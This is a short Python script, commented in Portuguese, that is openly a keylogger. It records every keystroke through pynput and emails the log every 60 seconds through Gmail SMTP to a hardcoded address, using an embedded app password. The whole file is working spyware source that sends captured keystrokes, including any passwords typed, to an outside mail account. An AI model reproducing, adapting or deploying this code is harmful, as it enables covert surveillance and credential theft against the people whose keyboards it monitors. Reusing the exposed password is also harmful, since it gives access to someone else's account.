import smtplib
from email.mime.text import MIMEText
from threading import Timer
from pynput import keyboard

# CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "teles.keylogger@gmail.com"
EMAIL_DESTINO = "teles.keylogger@gmail.com"
SENHA_EMAIL = "reojlnfwebwigvqk"

log = ""


def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["Subject"] = "Dados capturados pelo keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            log = ""
        except Exception as e:
            print("Erro ao enviar:", e)

    # Agendar envio a cada 60 segundos
    Timer(60, enviar_email).start()


def on_press(key):
    global log
    try:
        if hasattr(key, "char") and key.char is not None:
            log += key.char
        else:
            raise AttributeError
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass


# Inicia o keylogger e envio automático
with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()